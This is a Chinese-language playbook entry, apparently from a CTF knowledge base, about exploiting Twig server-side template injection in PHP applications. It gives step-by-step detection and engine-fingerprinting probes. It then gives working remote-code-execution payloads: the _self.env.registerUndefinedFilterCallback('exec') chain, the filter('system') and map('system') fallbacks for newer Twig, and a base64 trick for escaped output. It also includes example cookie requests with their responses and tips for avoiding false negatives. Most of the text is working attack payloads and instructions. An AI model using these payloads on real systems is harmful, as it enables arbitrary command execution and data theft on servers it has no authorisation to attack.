---
id: twig-ssti-self-env-registerundefinedfiltercallback-rce
name: Twig SSTI：_self.env 注册未定义 filter 回调实现 RCE（PHP 侧，区别于 Jinja2）
description: PHP/Twig 模板注入确认后，用 _self.env.registerUndefinedFilterCallback("exec") + getFilter("cat /flag") 直接命令执行；含 Twig 与 Jinja2 的判别方法。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-01
---

# Twig SSTI：_self.env 注册未定义 filter 回调实现 RCE（PHP 侧，区别于 Jinja2）

## 触发信号
- 响应头 `x-powered-by: PHP/7.x`，回显点（问候语、用户名、cookie 值）被服务端渲染。
- `{{2*3}}` → 回显 `6`（不是字面量 `{{2*3}}`）→ 确认模板注入。
- 关键判别：**`{{7*'7'}}` 在 Twig 下返回 `49`，在 Jinja2 下返回 `7777777`**。返回 49 且栈是 PHP → 走 Twig 路线，别去试 `__globals__`/`__subclasses__`（那是 Python 的，Twig 里必然报错）。
- 旁证：`{{_self.env}}` 能正常渲染（Twig 的 `_self` 是 `Twig\Template` 实例，暴露 `env`）；Smarty/Blade 下会直接报错。

## 步骤
1. **确认注入**：`{{2*3}}` → `6`。若回显被包在标签里（如 `<h2>Hello 6</h2>`），说明整段 cookie/参数被当模板 `createTemplate()` 编译。
2. **确认引擎**：`{{7*'7'}}` → `49` = Twig；`7777777` = Jinja2。再发 `{{_self.env}}`，Twig 会打印出 `Twig\Environment` 对象（或至少不报错）。
3. **RCE（Twig 1.x/2.x 经典链）**：`_self.env` 暴露 `Twig\Environment`，其 `registerUndefinedFilterCallback()` 允许把任意 PHP 函数注册成"未定义 filter 的回调"，随后 `getFilter()` 触发调用：
   ```
   {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag")}}
   ```
   两条语句必须**写在同一个模板里**（先注册、后触发），顺序不能反。
4. **读文件/列目录**：把 `exec` 换成 `system`、`passthru`、`shell_exec` 均可；命令里带空格没问题，`getFilter("cat /flag")` 的整个字符串就是命令。
5. **无回显时**：`getFilter` 的返回值是命令输出，直接 `{{...}}` 打印即可；若被 HTML 转义，用 `base64` 包一层：`getFilter("base64 /flag")`。
6. **Twig 3.x / 沙箱环境**：`_self.env` 可能被 `SandboxExtension` 限制，`registerUndefinedFilterCallback` 不可用；此时退回 `{{['cat /flag']|filter('system')}}`（Twig 2.4.0–2.9.x 的 `filter` 函数 RCE）或 `{{['id']|map('system')|join}}`。

## 证据
- 注入确认：`Cookie: user={{2*3}}` → 响应体 `<h2>Hello 6</h2>`（HTTP 200）。
- 引擎判别：`{{7*'7'}}` → `49`（Twig），排除 Jinja2。
- RCE：`Cookie: user={{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag")}}` → 响应体 `<h2>Hello <flag 已隐去></h2>`，命令输出原样落在问候语位置。

## 坑
- **别把 Jinja2 的链套到 Twig 上**：`{{''.__class__.__mro__}}`、`{{lipsum.__globals__}}`、`{{config}}` 在 Twig 里全是语法/未定义错误，会浪费大量轮次。先用 `{{7*'7'}}` 分流。
- **两条 `{{}}` 必须同模板**：`registerUndefinedFilterCallback` 注册的回调只在该 `Environment` 实例内有效，分两次请求（两次渲染）会失效。
- **`_self` 不是 `self`**：Twig 里写 `{{self}}` 得到的是当前模板名字符串，没有 `env`；必须 `_self.env`。
- **注入点常在 cookie 而非参数**：登录后 `Set-Cookie: user=<输入>`，随后页面把该 cookie 值拼进模板。此时**必须同时带上有效的会话 cookie**（如 `PHPSESSID`），否则页面走"未登录"分支、根本不渲染模板 —— 只发 `user={{2*3}}` 会看到登录表单，极易误判"没有 SSTI"。
- 回显位置就是命令输出位置（本例在 `<h2>Hello ...</h2>` 里），别去翻响应头或 302 的 Location。
